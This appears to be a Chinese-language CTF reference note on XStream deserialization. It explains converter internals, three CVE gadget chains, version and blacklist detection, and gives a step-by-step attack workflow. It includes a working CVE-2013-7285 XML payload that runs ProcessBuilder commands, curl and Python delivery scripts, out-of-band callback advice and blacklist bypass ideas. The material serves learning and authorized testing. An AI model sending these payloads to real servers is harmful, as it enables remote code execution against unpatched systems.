---
title: XStream 反序列化：转换器机制、CVE 链差异与 CTF 载荷构造
categories: ["web"]
topics: ["XStream", "反序列化", "CVE-2013-7285", "CVE-2020-26217", "CVE-2021-21351"]
signals: ["fromXML", "XStream", "dynamic-proxy", "EventHandler", "ImageIO$ContainsFilter"]
load_when: 看到 XML 请求进入 XStream.fromXML、报 XStream 异常，或需要判断转换器、黑名单与版本时
---

# XStream 反序列化：转换器机制、CVE 链差异与 CTF 载荷构造

> **适用版本**：XStream 1.4.5–1.4.20；JDK 8–17；Spring Boot/Struts2 等使用 XStream 的 Web 应用
> **最后更新**：2026-12-06
> **覆盖**：XML 到对象的转换器机制、CVE-2013-7285/CVE-2020-26217/CVE-2021-21351 链式差异、黑名单绕过（动态代理/EventHandler）、CTF 载荷构造与版本判定
> **参考**：XStream 官方安全公告、CVE 记录、公开 PoC 与源码

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

XStream 的入口通常不是“一个叫 XStream 的接口”，而是 XML 请求体进入 `fromXML`、`unmarshal` 或某个封装方法。先确认 XML 是否被反序列化，再判断版本与黑名单。

本文用 `[已验证]` 表示本地或公开环境复现过，`[需实测]` 表示依赖 JDK 内部类/补丁级别，`[仅推测]` 表示只有源码路径依据。

### 第一信号

- 源码/反编译出现 `new XStream()`、`xstream.fromXML(...)`、`unmarshal(...)`、`XStream.setupDefaultSecurity`。
- 依赖中出现 `com.thoughtworks.xstream:xstream`，或 `WEB-INF/lib/xstream-*.jar`。
- 请求体是 XML，根节点形如 `<sorted-set>`、`<map>`、`<dynamic-proxy>`，或带 `class="..."` 属性。
- 报错包含 `com.thoughtworks.xstream`、`ForbiddenClassException`、`CannotResolveClassException`。
- 响应/日志出现 `ConversionException`、`SecurityException`，说明 XML 已进入转换器链。

### 5 分钟命令清单

```bash
unzip -l target.war | grep -Ei 'xstream|xmlpull|xpp3' | head -20
unzip -p target.war WEB-INF/lib/xstream-*.jar META-INF/MANIFEST.MF 2>/dev/null | head -20
grep -RIn --include='*.java' -E 'new XStream|fromXML|unmarshal|setupDefaultSecurity' . | head -40
grep -RIn --include='*.xml' -E 'xstream|XStream' . | head -20
curl -s -X POST -H 'Content-Type: application/xml' --data '<x/>' http://target/api | head -20
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| `CannotResolveClassException: sorted-set` | 别名不可用，或输入未进入 XStream |
| `ForbiddenClassException: java.beans.EventHandler` | 已启用安全框架/黑名单，需换链或找允许类型 |
| `SecurityException: ForbiddenClassException` | 目标 XStream 版本较新，默认黑名单生效 |
| `ConversionException: No field ...` | 字段名/类型与目标 JDK 类不匹配 |
| 请求后进程启动/回连 | 链已打通，优先确认命令与回显 |
| 只报 XML 解析错误 | 请求体格式或 Content-Type 不对，尚未到反序列化 |
| 栈中出现 `TreeUnmarshaller` | 已进入 XStream 解析器，重点看转换器 |
| 栈中出现 `DynamicProxyConverter` | 动态代理链可能可用 |

> 结论：先用无害 XML 证明“解析到了 XStream”，再用版本/黑名单探测选择链；不要直接发 `ProcessBuilder` 载荷。

## 核心知识点

### 1. XStream 的分层结构

`XStream` 是门面，内部由 `HierarchicalStreamDriver`、`ConverterLookup`、`Mapper`、`MarshallingStrategy` 组成。反序列化时，`TreeUnmarshaller` 按 XML 节点选择转换器，再由 `Mapper` 把别名/`class` 属性还原成 `Class`。

- `HierarchicalStreamDriver`：常见 `XppDriver`（XML Pull Parser）与 `DomDriver`；决定解析器行为，不决定安全性。
- `Mapper`：维护别名、默认实现、字段别名；`class` 属性可指定真实类名。
- `ConverterLookup`：按 `canConvert` 选择转换器；顺序由 `PrioritizedList` 决定。
- `SecurityMapper`：XStream 1.4.7+ 的安全包装，负责黑名单/白名单校验。
- `MarshallingStrategy`：决定对象图如何读写；`TreeMarshallingStrategy` 常见。

### 2. 转换器机制：谁把 XML 变成对象

XStream 不依赖 Java 原生序列化，而是用转换器逐节点构造对象。危险点在于某些转换器允许“指定类 + 指定字段”，并能绕过构造器。

- `ReflectionConverter`：按字段反射赋值，可创建无参构造器不可用的对象；大多数 gadget 的入口。
- `MapConverter` / `CollectionConverter` / `ArrayConverter`：还原 Map、List、数组，常被用来构造触发 `hashCode`/`equals` 的容器。
- `DynamicProxyConverter`：识别 `dynamic-proxy` 节点，生成实现指定接口的 `Proxy`，并绑定 `InvocationHandler`。
- `ThrowableConverter`：还原异常对象；某些链利用异常 `toString`/`getMessage`。
- `Converter` 的 `canConvert` 只看类型，不保证类型安全；黑名单必须覆盖“中间类”，否则会被绕过。
- 字段名来自目标类的真实字段，混淆/裁剪过的 JDK 类字段名可能不同，载荷需按版本调整。

### 3. CVE-2013-7285：动态代理 + EventHandler

这是最经典的 XStream RCE 链。核心不是 `EventHandler` 本身，而是让容器在比较/哈希时调用动态代理的 `compareTo`，从而进入 `EventHandler.invoke`，再反射调用 `ProcessBuilder.start`。

```xml
<sorted-set>
  <string>foo</string>
  <dynamic-proxy>
    <interface>java.lang.Comparable</interface>
    <handler class="java.beans.EventHandler">
      <target class="java.lang.ProcessBuilder">
        <command>
          <string>calc</string>
        </command>
      </target>
      <action>start</action>
    </handler>
  </dynamic-proxy>
</sorted-set>
```

- 影响版本：XStream 1.4.6 及更早，`[已验证]`；1.4.7 起加入安全框架/黑名单。
- 触发点：`TreeSet` 插入第二个元素时调用 `compareTo`；动态代理把调用转给 `EventHandler`。
- `EventHandler` 的 `action=start` 对应 `ProcessBuilder.start()`；`target` 里的 `command` 是命令数组。
- 该链依赖 `java.beans.EventHandler` 未被禁用；新版本默认黑名单通常会拦截。
- 变体：把 `sorted-set` 换成 `priority-queue`、`tree-map`，本质都是触发比较器/`compareTo`。

### 4. CVE-2020-26217：容器 + Method 持有类

2013 链被黑名单覆盖后，2020 链改走 `java.util.HashMap` 的键比较/哈希，并利用 JDK 内部 `javax.imageio.ImageIO$ContainsFilter` 持有 `Method`，在 `filter` 时执行 `Method.invoke`。

- 影响版本：XStream 1.4.13 及更早，1.4.14 修复，`[需实测]` 具体 JDK 补丁。
- 触发点：`HashMap` 插入/扩容时比较键，调用 `ContainsFilter.filter`，最终反射调用 `ProcessBuilder.start`。
- 与 2013 链差异：不依赖动态代理和 `EventHandler`，而是利用“容器比较 + JDK 内部过滤器类”。
- 载荷通常需要两个键：一个恶意 `ContainsFilter`，一个同 hash/equals 路径的字符串，促使比较发生。
- `Method` 对象的字段在不同 JDK 版本不同，直接照搬公开 XML 可能报 `ConversionException`；按目标 JDK 调整字段。
- 修复方式：1.4.14 将相关类加入默认黑名单，并改进安全框架。

### 5. CVE-2021-21351：黑名单之后的 JDK 内部链

2021 系列是“在黑名单已经覆盖前两代链”的背景下出现的绕过。公开分析通常把它归为 JDK 内部类组合链，利用 `TemplatesImpl`/`RdnEntry`/`XString` 等类之间的 `compareTo`、`equals`、`toString` 触发二次调用。

- 影响版本：XStream 1.4.15 及更早，1.4.16 修复，`[需实测]` 具体链与 JDK 构建。
- 与 2013 链差异：不再依赖 `EventHandler`；与 2020 链差异：不再依赖 `ImageIO$ContainsFilter`。
- 常见触发面：`PriorityQueue`/`TreeSet` 的比较、`Rdn$RdnEntry.compareTo`、`XString.equals` 的字符串比较。
- 这类链高度依赖 `com.sun.*` 内部类字段与模块访问权限；JDK 8 成功率最高，JDK 17 常因强封装失败。
- 修复方式：1.4.16 扩充黑名单；仅升级到 1.4.15 不足以覆盖。
- CTF 中若目标版本未知，先发 2013 链探测黑名单，再按报错决定是否投入 2021 链。

### 6. 安全框架与版本边界

| 版本 | 默认安全行为 | 对 CTF 的含义 |
| --- | --- | --- |
| ≤1.4.6 | 无默认黑名单 | 2013 链可直接打 |
| 1.4.7–1.4.9 | 提供安全框架，需手动启用 | 目标可能仍裸奔，先探测 |
| 1.4.10–1.4.13 | 默认黑名单 | 2013 链多被拦，尝试 2020 链 |
| 1.4.14–1.4.15 | 黑名单扩充 | 2020 链被拦，尝试 2021 链 |
| 1.4.16–1.4.17 | 继续扩充 | 公开链大多被封，需新 gadget/配置错误 |
| 1.4.18+ | 安全框架更严格 | 优先找 `allowTypes` 过宽或自定义 Converter |

- `XStream.setupDefaultSecurity(xstream)` 只是启用默认黑名单，不等于“绝对安全”；还需 `allowTypes` 白名单。
- `xstream.addPermission(AnyTypePermission.ANY)` 或 `allowTypesByWildcard(new String[]{"*"})` 会直接抵消防护。
- `allowTypesByWildcard(new String[]{"com.example.**"})` 若包内有 gadget，也可能被利用。
- 版本判断不能只看 `pom.xml`，还要看实际 `WEB-INF/lib`；依赖冲突时旧 jar 可能仍在。

## 攻击链与解题流程

### Step 1：确认 XML 进入反序列化

**目的**：区分“XML 解析”与“XStream 对象还原”。

**命令**：
```bash
curl -s -X POST -H 'Content-Type: application/xml' \
  --data '<sorted-set><string>a</string></sorted-set>' \
  http://target/api | head -30
```

**前提**：有可访问的 XML 接口，或能上传 XML 配置文件。

**失败分支**：返回 415/400 说明 Content-Type 或格式不对；返回业务错误但无 XStream 栈，可能只做了 DOM 解析。

### Step 2：判定版本与黑名单

**目的**：选择 2013、2020 或 2021 链，避免盲目打封禁载荷。

**命令**：
```bash
unzip -p target.war WEB-INF/lib/xstream-*.jar META-INF/MANIFEST.MF | grep -i version
unzip -l target.war | grep -i xstream
curl -s -X POST -H 'Content-Type: application/xml' \
  --data '<dynamic-proxy><interface>java.lang.Comparable</interface></dynamic-proxy>' \
  http://target/api | head -20
```

**前提**：能读取 war/jar，或能从错误回显判断异常类型。

**失败分支**：`ForbiddenClassException` 说明黑名单生效；`CannotResolveClassException` 说明别名/类不可用，换 `class` 全名再试。

### Step 3：构造最小触发链

**目的**：先触发无害的 `compareTo`/`equals`，确认转换器路径，再换命令执行。

**命令**：
```bash
# 2013 链的无害版本：把 command 换成 sleep，观察耗时
curl -s -X POST -H 'Content-Type: application/xml' \
  --data-binary @xstream-2013.xml http://target/api
```

**前提**：目标 XStream ≤1.4.6 且 `EventHandler` 未被禁用。

**失败分支**：`ForbiddenClassException` 换 2020 链；`ConversionException` 检查字段名与 JDK 版本；无反应则确认 `fromXML` 是否真的被调用。

### Step 4：投递命令执行载荷

**目的**：在确认链可用后执行无害命令，验证回显/带外通道。

**命令**：
```bash
# 将 command 改为 curl 带外或写入唯一文件；CTF 中先 sleep 3 秒
python3 - <<'PY'
import requests
xml = open('xstream-2013.xml', 'rb').read()
requests.post('http://target/api', data=xml, headers={'Content-Type':'application/xml'}, timeout=10)
PY
```

**前提**：已确认链与字段；命令使用目标存在的二进制。

**失败分支**：命令无回显时改用 `curl`/`wget` 带外；若目标无出网，改用写文件后通过静态资源读取。

### Step 5：验证与清理

**目的**：确认执行结果，避免把“请求成功”当成“命令成功”。

**命令**：
```bash
# 带外监听，确认目标真的发起请求
python3 -m http.server 8000
# 或检查唯一文件/回显
curl -s http://target/static/probe.txt
```

**前提**：获得授权；CTF 中确认 flag 路径后再读取。

**失败分支**：只有 200 响应但无带外/文件，可能是链在 `Method.invoke` 前失败；回看目标异常栈与 JDK 版本。

## 常见变体与绕过

| 变体 | 关键点 | 适用条件 |
| --- | --- | --- |
| `TreeSet` + `dynamic-proxy` | `compareTo` 触发 `EventHandler` | XStream ≤1.4.6 |
| `PriorityQueue` + 动态代理 | 插入时比较元素 | 同 2013 链，别名可能不同 |
| `HashMap` + `ImageIO$ContainsFilter` | 键比较触发 `Method.invoke` | XStream ≤1.4.13 |
| `Rdn$RdnEntry` + `XString` | 比较/字符串转换触发二次调用 | 2021 链，JDK 8 较稳 |
| `TemplatesImpl` 组合 | 触发 `newTransformer` | 需 `com.sun.*` 可访问 |
| 自定义 `Converter` | 目标注册了宽松转换器 | 代码审计发现 `allowTypes` 过宽 |
| `AnyTypePermission` | 白名单被完全放开 | 配置错误，直接打公开链 |
| 别名污染 | 目标把危险类别名成业务类 | 需要知道别名映射 |

- 黑名单按类名匹配，绕过思路是找“未被列出但能调用危险方法”的中间类，而不是直接找 `ProcessBuilder`。
- 动态代理本身不是危险类，危险的是绑定到代理的 `InvocationHandler`；如果 `EventHandler` 被封，找其他 handler 或 JDK 内部类。
- 只封 `java.beans.EventHandler` 时，`sorted-set` 仍可能触发其他 `Comparable` 代理；先探测代理是否可创建。
- `allowTypesByWildcard` 的 `*` 匹配可能覆盖整个包；审计时重点看 `allowTypes`、`addPermission`、`processAnnotations`。
- 不要依赖 `class` 属性大小写/别名变体绕过现代黑名单；`SecurityMapper` 会解析真实类名。

## 工具与脚本模板

### 依赖与版本

| 工具 | 用途 | 版本/备注 |
| --- | --- | --- |
| xstream-1.4.6.jar | 复现 2013 链 | 需 JDK 8 |
| xstream-1.4.13.jar | 复现 2020 链 | 需匹配 JDK 内部类 |
| xstream-1.4.15.jar | 复现 2021 链 | 以公开 PoC 为准 |
| `mvn dependency:tree` | 查实际依赖版本 | 注意传递依赖 |
| `unzip -l` | 查 WAR 内 jar | 旧版本可能残留 |
| `ysoserial` | 不直接用于 XStream | 可借 gadget 思路 |
| Burp Suite | 改 XML/Content-Type | 便于观察回显 |

### 模板 1：2013 链 XML（无害验证版）

```xml
<sorted-set>
  <string>foo</string>
  <dynamic-proxy>
    <interface>java.lang.Comparable</interface>
    <handler class="java.beans.EventHandler">
      <target class="java.lang.ProcessBuilder">
        <command>
          <string>sleep</string>
          <string>3</string>
        </command>
      </target>
      <action>start</action>
    </handler>
  </dynamic-proxy>
</sorted-set>
```

发送时使用 `Content-Type: application/xml`，并确认目标 XStream 版本 ≤1.4.6；若返回 `ForbiddenClassException`，不要继续堆载荷。

### 模板 2：版本与黑名单探测脚本

```python
import requests

url = "http://target/api"
headers = {"Content-Type": "application/xml"}
probes = {
    "alias": "<sorted-set><string>a</string></sorted-set>",
    "proxy": "<dynamic-proxy><interface>java.lang.Comparable</interface></dynamic-proxy>",
    "event": '<dynamic-proxy><interface>java.lang.Comparable</interface>'
             '<handler class="java.beans.EventHandler"/></dynamic-proxy>',
}
for name, body in probes.items():
    r = requests.post(url, data=body, headers=headers, timeout=10)
    print(name, r.status_code, r.text[:200].replace("\n", " "))
```

根据 `ForbiddenClassException`/`CannotResolveClassException` 的差异判断黑名单层级；脚本只做探测，不包含命令执行。

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 XML 解析当反序列化 | 请求 200 但无 XStream 栈 | 发送带 `dynamic-proxy` 的探针，观察异常类 |
| 版本只看 pom | 实际仍加载旧 jar | `unzip -l` 查 `WEB-INF/lib`，`mvn dependency:tree` |
| 2013 链字段写错 | `ConversionException` | 对照 XStream 1.4.6 的 `TreeSet`/`EventHandler` 字段 |
| 黑名单已生效 | `ForbiddenClassException` | 换 2020/2021 链，或找允许类型 |
| `Method` 字段不匹配 | `No field`/`IllegalArgumentException` | 按目标 JDK 的 `ImageIO` 源码调整 XML |
| 命令无回显 | 请求成功但无结果 | 用 `sleep`/`curl` 带外，确认执行而非仅解析 |
| 大小写/别名误判 | `CannotResolveClassException` | 用 `class="全限定名"` 代替别名 |
| JDK 17 强封装 | `InaccessibleObjectException` | 换不依赖 `com.sun.*` 私有字段的链 |

## 进阶方向

- 对比 XStream 1.4.6、1.4.13、1.4.15 的默认黑名单，列出每个版本“新增封禁类”，建立链与版本映射。
- 研究 `SecurityMapper` 的 `realClass` 解析与 `allowTypesByWildcard` 匹配逻辑，寻找配置层绕过。
- 关注 `DynamicProxyConverter` 与 `EventHandler` 之外的 `InvocationHandler`，以及 JDK 内部 `Method` 持有类。
- 在 CTF 中把 XStream 与文件上传/配置解析结合：XML 配置文件、备份恢复、导入功能都可能是入口。
- 防御视角：升级到 1.4.20+、启用白名单、禁止 `AnyTypePermission`、对 XML 入口做结构校验。

## 参考来源

1. XStream 官方安全公告 — https://x-stream.github.io/security.html（访问于 2026-12-06）
2. XStream 1.4.14 发布说明 — https://x-stream.github.io/changes.html（访问于 2026-12-06）
3. CVE-2013-7285 — https://nvd.nist.gov/vuln/detail/CVE-2013-7285（访问于 2026-12-06）
4. CVE-2020-26217 — https://nvd.nist.gov/vuln/detail/CVE-2020-26217（访问于 2026-12-06）
5. CVE-2021-21351 — https://nvd.nist.gov/vuln/detail/CVE-2021-21351（访问于 2026-12-06）
6. XStream GitHub — https://github.com/x-stream/xstream（访问于 2026-12-06）
7. XStream 安全框架文档 — https://x-stream.github.io/security.html#framework（访问于 2026-12-06）
8. 公开 XStream 反序列化分析（CVE-2020-26217 PoC） — https://github.com/x-stream/xstream/issues（访问于 2026-12-06）
